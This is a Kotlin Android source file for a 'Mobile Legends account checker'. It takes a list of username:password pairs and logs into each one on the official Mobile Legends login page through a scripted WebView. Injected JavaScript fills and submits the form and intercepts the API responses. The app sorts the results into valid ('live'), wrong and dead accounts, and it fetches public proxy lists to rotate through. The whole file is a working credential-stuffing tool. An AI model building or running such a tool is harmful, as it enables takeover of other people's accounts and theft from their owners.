package com.example.mlbbchecker

import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.os.Environment
import android.provider.Settings
import android.webkit.*
import android.widget.Button
import android.widget.FrameLayout
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.activity.ComponentActivity
import androidx.activity.result.contract.ActivityResultContracts
import org.json.JSONObject
import java.io.File
import java.io.InputStreamReader
import java.util.concurrent.Executors

class MainActivity : ComponentActivity() {
    private lateinit var webView: WebView
    private lateinit var container: FrameLayout
    private val queue = ArrayDeque<Pair<String, String>>()
    private var busy = false
    private var uiReady = false
    private var paused = false
    
    private val live = mutableListOf<String>()
    private val liveNeedEmail = mutableListOf<String>()
    private val wrong = mutableListOf<String>()
    private val die = mutableListOf<String>()
    private val other = mutableListOf<String>()
    
    private var currentEntry = ""
    private var processed = false
    private var totalAccounts = 0
    
    private val proxies = mutableListOf<String>()
    private var proxyIndex = 0
    private val proxyLock = Any()
    private val ioExecutor = Executors.newSingleThreadExecutor()
    
    private val proxySources = listOf(
        "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=id,sg,my,th,vn,ph,jp,kr&ssl=all&anonymity=all",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
        "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt"
    )
    
    private val filePickerLauncher = registerForActivityResult(
        ActivityResultContracts.GetContent()
    ) { uri: Uri? -> if (uri != null) loadFromUri(uri) }
    
    private fun getTargetDir(): File {
        val dir = File(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS), "@@Checker")
        if (!dir.exists()) {
            dir.mkdirs()
            Toast.makeText(this, "Folder dibuat: ${dir.absolutePath}", Toast.LENGTH_LONG).show()
        }
        return dir
    }
    
    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        
        // Cek izin All Files Access
        if (!Environment.isExternalStorageManager()) {
            Toast.makeText(this, "Izin akses file diperlukan!", Toast.LENGTH_LONG).show()
            try {
                val intent = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                intent.data = Uri.parse("package:${packageName}")
                startActivity(intent)
            } catch (e: Exception) {
                val intent = Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION)
                startActivity(intent)
            }
            return
        }
        
        // Buat layout container
        container = FrameLayout(this)
        setContentView(container)
        
        webView = WebView(this)
        container.addView(webView, FrameLayout.LayoutParams.MATCH_PARENT, FrameLayout.LayoutParams.MATCH_PARENT)
        
        webView.settings.apply {
            javaScriptEnabled = true
            domStorageEnabled = true
            userAgentString = "Mozilla/5.0 (Linux; Android 14; TECNO AE10 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/159.0.8154.107 Mobile Safari/537.36;UniWebView;mtakit"
        }
        webView.addJavascriptInterface(Bridge(), "AndroidBridge")
        webView.webViewClient = object : WebViewClient() {
            override fun onPageFinished(v: WebView?, url: String?) {
                v?.evaluateJavascript(JS_INJECT, null)
                // Tambah log untuk debug
                v?.evaluateJavascript("console.log('Page loaded: ' + document.title)", null)
                
                if (url?.contains("login-new") == true && !uiReady) {
                    uiReady = true
                    // Tambah delay lebih lama
                    v?.postDelayed({ 
                        v.evaluateJavascript("showPicker()", null)
                        // Fallback: kalau JS gagal, tampilkan native picker
                        v?.postDelayed({
                            if (!hasPicker()) showNativePicker()
                        }, 2000)
                    }, 2000)
                }
            }
        }
        
        // Tambah tombol native sebagai fallback
        showNativePicker()
        
        webView.loadUrl("https://mtacc.mobilelegends.com/v3.0/inapp/login-new")
    }
    
    private fun hasPicker(): Boolean {
        return container.findViewById<View>(android.R.id.button1) != null || 
               container.findViewById<View>(android.R.id.text1) != null
    }
    
    private fun showNativePicker() {
        // Hapus picker lama kalau ada
        container.findViewById<LinearLayout>(android.R.id.custom)?.let { container.removeView(it) }
        
        val layout = LinearLayout(this).apply {
            id = android.R.id.custom
            orientation = LinearLayout.VERTICAL
            setPadding(50, 100, 50, 50)
            setBackgroundColor(0xFF1a1a1a.toInt())
        }
        
        val title = TextView(this).apply {
            text = "MLBB Checker"
            textSize = 24f
            setTextColor(0xFF00ff00.toInt())
            setPadding(0, 0, 0, 30)
        }
        
        val subtitle = TextView(this).apply {
            text = "Pilih file list.txt dari HP kamu"
            textSize = 16f
            setTextColor(0xFFFFFFFF.toInt())
            setPadding(0, 0, 0, 50)
        }
        
        val btnPick = Button(this).apply {
            text = "PILIH FILE"
            textSize = 18f
            setBackgroundColor(0xFF007bff.toInt())
            setTextColor(0xFFFFFFFF.toInt())
            setPadding(30, 20, 30, 20)
            setOnClickListener { doPickFile() }
        }
        
        val btnResume = Button(this).apply {
            text = "RESUME"
            textSize = 18f
            setBackgroundColor(0xFF28a745.toInt())
            setTextColor(0xFFFFFFFF.toInt())
            setPadding(30, 20, 30, 20)
            setOnClickListener { resumeFromProgress() }
        }
        
        layout.addView(title)
        layout.addView(subtitle)
        layout.addView(btnPick)
        layout.addView(btnResume)
        
        container.addView(layout, FrameLayout.LayoutParams(
            FrameLayout.LayoutParams.MATCH_PARENT,
            FrameLayout.LayoutParams.WRAP_CONTENT
        ).apply {
            gravity = android.view.Gravity.CENTER
        })
    }
    
    fun doPickFile() { 
        try { 
            filePickerLauncher.launch("text/plain") 
        } catch (e: Exception) {
            Toast.makeText(this, "Gagal buka file picker: ${e.message}", Toast.LENGTH_LONG).show()
        }
    }
    
    private fun loadFromUri(uri: Uri) {
        try {
            val lines = InputStreamReader(contentResolver.openInputStream(uri)).readLines()
            lines.filter { ":" in it && !it.startsWith("#") }.forEach {
                val p = it.split(":", limit = 2)
                if (p.size == 2 && p[0].isNotBlank() && p[1].isNotBlank()) queue.add(p[0] to p[1])
            }
            totalAccounts = queue.size
            
            // Hapus native picker
            container.findViewById<LinearLayout>(android.R.id.custom)?.let { container.removeView(it) }
            
            webView.evaluateJavascript("hidePicker();log('=== DIMUAT $totalAccounts AKUN ===');", null)
            
            if (queue.isEmpty()) {
                Toast.makeText(this, "File kosong!", Toast.LENGTH_LONG).show()
                showNativePicker()
            } else {
                Toast.makeText(this, "${queue.size} akun dimuat", Toast.LENGTH_SHORT).show()
                startProxyFetcher()
                next()
            }
        } catch (e: Exception) { 
            Toast.makeText(this, "Err: ${e.message}", Toast.LENGTH_LONG).show() 
        }
    }
    
    private var proxyFetcher: java.util.concurrent.ScheduledFuture<*>? = null
    private fun startProxyFetcher() {
        val scheduler = java.util.concurrent.Executors.newSingleThreadScheduledExecutor()
        proxyFetcher = scheduler.scheduleAtFixedRate({ fetchProxies() }, 0, 3, java.util.concurrent.TimeUnit.MINUTES)
    }
    
    private fun fetchProxies() {
        var totalNew = 0
        for (source in proxySources) {
            try {
                val conn = java.net.URL(source).openConnection() as java.net.HttpURLConnection
                conn.connectTimeout = 15000; conn.readTimeout = 15000
                conn.setRequestProperty("User-Agent", "Mozilla/5.0")
                val lines = InputStreamReader(conn.inputStream).readLines()
                val newProxies = lines.filter { it.contains(":") && it.split(":").size == 2 && it.split(":")[1].toIntOrNull() != null }
                synchronized(proxyLock) {
                    val existing = proxies.toSet()
                    newProxies.forEach { if (it !in existing) proxies.add(it) }
                }
                totalNew += newProxies.size
            } catch (e: Exception) {}
        }
        runOnUiThread { webView.evaluateJavascript("log('proxy: +$totalNew baru (total ${proxies.size})')", null) }
    }
    
    private fun getNextProxy(): String? {
        synchronized(proxyLock) {
            if (proxies.isEmpty()) return null
            val proxy = proxies[proxyIndex % proxies.size]; proxyIndex++; return proxy
        }
    }
    
    fun togglePause() {
        paused = !paused
        if (paused) {
            saveProgressNow()
            webView.evaluateJavascript("log('[PAUSED] Checking dihentikan.');", null)
            // Tambah tombol resume native
            showResumeButton()
        } else {
            webView.evaluateJavascript("log('[RESUMED] Lanjut checking...');", null)
            container.findViewById<Button>(android.R.id.button2)?.let { container.removeView(it) }
            if (!busy && queue.isNotEmpty()) next()
        }
    }
    
    private fun showResumeButton() {
        val btnResume = Button(this).apply {
            id = android.R.id.button2
            text = "RESUME CHECKING"
            textSize = 18f
            setBackgroundColor(0xFF28a745.toInt())
            setTextColor(0xFFFFFFFF.toInt())
            setPadding(30, 20, 30, 20)
            setOnClickListener { togglePause() }
        }
        
        container.addView(btnResume, FrameLayout.LayoutParams(
            FrameLayout.LayoutParams.WRAP_CONTENT,
            FrameLayout.LayoutParams.WRAP_CONTENT
        ).apply {
            gravity = android.view.Gravity.BOTTOM or android.view.Gravity.CENTER_HORIZONTAL
            bottomMargin = 100
        })
    }
    
    private fun saveProgressNow() {
        ioExecutor.execute {
            try {
                val dir = getTargetDir()
                // Tulis semua file, bahkan kalau kosong
                mapOf(
                    "live.txt" to live,
                    "live_need_email.txt" to liveNeedEmail,
                    "wrong.txt" to wrong,
                    "die.txt" to die,
                    "other.txt" to other
                ).forEach { (n, l) ->
                    val file = File(dir, n)
                    file.writeText(l.joinToString("\n"))
                    // Log untuk debug
                    runOnUiThread {
                        webView.evaluateJavascript("log('[SAVE] $n: ${l.size} items -> ${file.absolutePath}')", null)
                    }
                }
                
                val progress = JSONObject()
                progress.put("totalAccounts", totalAccounts)
                progress.put("proxyIndex", proxyIndex)
                val queueArr = org.json.JSONArray()
                queue.forEach { queueArr.put("${it.first}:${it.second}") }
                progress.put("remainingQueue", queueArr)
                File(dir, "progress.json").writeText(progress.toString(2))
            } catch (e: Exception) {
                runOnUiThread {
                    Toast.makeText(this@MainActivity, "Save error: ${e.message}", Toast.LENGTH_LONG).show()
                }
            }
        }
    }
    
    private fun loadProgress(): Boolean {
        try {
            val dir = getTargetDir()
            val f = File(dir, "progress.json")
            if (!f.exists()) return false
            val progress = JSONObject(f.readText())
            totalAccounts = progress.optInt("totalAccounts", 0)
            proxyIndex = progress.optInt("proxyIndex", 0)
            val remainingArr = progress.optJSONArray("remainingQueue")
            if (remainingArr != null) {
                for (i in 0 until remainingArr.length()) {
                    val line = remainingArr.getString(i)
                    if (":" in line) {
                        val p = line.split(":", limit = 2)
                        queue.add(p[0] to p[1])
                    }
                }
            }
            return queue.isNotEmpty()
        } catch (e: Exception) { return false }
    }
    
    fun resumeFromProgress() {
        if (loadProgress()) {
            container.findViewById<LinearLayout>(android.R.id.custom)?.let { container.removeView(it) }
            webView.evaluateJavascript("hidePicker();log('=== RESUME: ${queue.size} akun tersisa ===');", null)
            startProxyFetcher()
            next()
        } else {
            Toast.makeText(this, "Tidak ada progress tersimpan!", Toast.LENGTH_LONG).show()
        }
    }
    
    private fun next() {
        if (paused) return
        val item = queue.removeFirstOrNull() ?: return selesai()
        busy = true; processed = false
        currentEntry = "${item.first}:${item.second}"
        val esc = { s: String -> s.replace("\\", "\\\\").replace("'", "\\'") }
        val proxy = getNextProxy()
        if (proxy != null) {
            webView.evaluateJavascript("setProxy('$proxy');doLogin('${esc(item.first)}','${esc(item.second)}')", null)
        } else {
            webView.evaluateJavascript("doLogin('${esc(item.first)}','${esc(item.second)}')", null)
        }
    }
    
    private fun handleResult(code: Int) {
        if (processed) return
        processed = true
        when {
            code == 0 -> {
                live.add(currentEntry)
                webView.evaluateJavascript("log('[LIVE] $currentEntry')", null)
            }
            code == 1086 -> {
                liveNeedEmail.add(currentEntry)
                webView.evaluateJavascript("log('[LIVE_NEED_EMAIL] $currentEntry')", null)
                currentEntry = ""
                busy = false
                saveProgressNow()
                webView.evaluateJavascript("log('[RELOAD] Halaman login di-reload...');", null)
                uiReady = false
                webView.webViewClient = object : WebViewClient() {
                    override fun onPageFinished(v: WebView?, url: String?) {
                        v?.evaluateJavascript(JS_INJECT, null)
                        if (url?.contains("login-new") == true) {
                            uiReady = true
                            if (queue.isNotEmpty() && !paused) {
                                v?.postDelayed({ next() }, 1500)
                            }
                        }
                    }
                }
                webView.loadUrl("https://mtacc.mobilelegends.com/v3.0/inapp/login-new")
                return
            }
            code == 1002 -> {
                wrong.add(currentEntry)
                webView.evaluateJavascript("log('[WRONG] $currentEntry')", null)
            }
            code == 1001 -> {
                die.add(currentEntry)
                webView.evaluateJavascript("log('[DIE] $currentEntry')", null)
            }
            else -> {
                other.add(currentEntry)
                webView.evaluateJavascript("log('[OTHER] $currentEntry (code=$code)')", null)
            }
        }
        currentEntry = ""
        busy = false
        saveProgressNow()
        next()
    }
    
    private fun selesai() {
        proxyFetcher?.cancel(true)
        saveProgressNow()
        webView.evaluateJavascript(
            "hidePicker();log('=== SELESAI ===');log('LIVE: ${live.size}');log('LIVE_NEED_EMAIL: ${liveNeedEmail.size}');log('WRONG: ${wrong.size}');log('DIE: ${die.size}');log('OTHER: ${other.size}');log('File disimpan di: ${getTargetDir().absolutePath}');", 
            null
        )
    }
    
    inner class Bridge {
        @JavascriptInterface fun onResult(json: String) {
            runOnUiThread {
                val code = Regex("\"code\":(-?\\d+)").find(json)?.groupValues?.get(1)?.toIntOrNull() ?: -1
                handleResult(code)
            }
        }
        @JavascriptInterface fun pickFile() { runOnUiThread { doPickFile() } }
        @JavascriptInterface fun togglePause() { runOnUiThread { togglePause() } }
        @JavascriptInterface fun resumeFromProgress() { runOnUiThread { resumeFromProgress() } }
    }
    
    companion object {
        private val JS_INJECT = """
var currentProxy = null;
function setProxy(p) { currentProxy = p; log('[PROXY] ' + p); }
function ensureLog(){var b=document.getElementById('mllog');if(!b){b=document.createElement('div');b.id='mllog';b.style='position:fixed;left:0;right:0;bottom:0;max-height:40vh;overflow:auto;background:#000;color:#0f0;font:12px monospace;padding:6px;z-index:999999;';document.body.appendChild(b);}return b;}
function log(m){var b=ensureLog();var d=document.createElement('div');d.textContent=new Date().toLocaleTimeString()+' '+m;b.appendChild(d);b.scrollTop=b.scrollHeight;}
function showPicker(){if(document.getElementById('mlpick'))return;var d=document.createElement('div');d.id='mlpick';d.style='position:fixed;top:0;left:0;right:0;bottom:0;background:#111;color:#fff;font:16px monospace;display:flex;flex-direction:column;align-items:center;justify-content:center;z-index:999998;';d.innerHTML='<h2 style=color:#0f0>MLBB Checker</h2><p>Pilih file list.txt</p><button id="btnPick" style="padding:14px 28px;font-size:16px;background:#007bff;color:#fff;border:none;border-radius:8px;margin:8px;">PILIH FILE</button><button id="btnResume" style="padding:14px 28px;font-size:16px;background:#28a745;color:#fff;border:none;border-radius:8px;margin:8px;">RESUME</button>';document.querySelector('#btnPick').onclick=function(){AndroidBridge.pickFile();};document.querySelector('#btnResume').onclick=function(){AndroidBridge.resumeFromProgress();};document.body.appendChild(d);}
function hidePicker(){var p=document.getElementById('mlpick');if(p)p.remove();}
var XO=XMLHttpRequest.prototype.open,XS=XMLHttpRequest.prototype.send;
XMLHttpRequest.prototype.open=function(m,u){this.__u=u;return XO.apply(this,arguments);};
XMLHttpRequest.prototype.send=function(){var s=this;s.addEventListener('load',function(){try{if(String(s.__u).indexOf('accountmtapi')>=0){var d=JSON.parse(s.responseText);log('XHR '+window.__acc+' code='+d.code+' msg='+(d.message||''));AndroidBridge.onResult(JSON.stringify({acc:window.__acc,code:d.code,msg:d.message}));}}catch(e){log('XHR parse err');}});return XS.apply(this,arguments);};
var OF=window.fetch;window.fetch=async function(){var a=arguments;var r=await OF.apply(null,a);try{if(String(a[0]).indexOf('accountmtapi')>=0){var d=await r.clone().json();log('FETCH '+window.__acc+' code='+d.code);AndroidBridge.onResult(JSON.stringify({acc:window.__acc,code:d.code,msg:d.message}));}}catch(e){}return r;};
function setVal(el,v){var d=Object.getOwnPropertyDescriptor(Object.getPrototypeOf(el),'value');d.set.call(el,v);el.dispatchEvent(new Event('input',{bubbles:true}));el.dispatchEvent(new Event('change',{bubbles:true}));}
function doLogin(acc,pwd,t){t=t||0;window.__acc=acc;var ins=[].slice.call(document.querySelectorAll('input'));var p=ins.filter(function(i){return i.type==='password';})[0];var u=ins.filter(function(i){return i.type!=='password';})[0];if(!u||!p){if(t<15){log('no input #'+t);setTimeout(function(){doLogin(acc,pwd,t+1);},400);}else{log('NO INPUT');AndroidBridge.onResult(JSON.stringify({acc:acc,code:-1}));}return;}log('input OK');setVal(u,acc);setVal(p,pwd);var els=[].slice.call(document.querySelectorAll('button,div,span,a'));var btn=null;for(var i=0;i<els.length;i++){if(/login/i.test(els[i].textContent)&&els[i].offsetParent){btn=els[i];break;}}if(btn){log('click login');btn.click();}else if(u.form){log('submit form');u.form.requestSubmit();}else{log('NO BUTTON');AndroidBridge.onResult(JSON.stringify({acc:acc,code:-1}));return;}setTimeout(function(){if(window.__acc===acc){log('TIMEOUT '+acc);AndroidBridge.onResult(JSON.stringify({acc:acc,code:-1}));}},9000);}
""".trimIndent()
    }
}
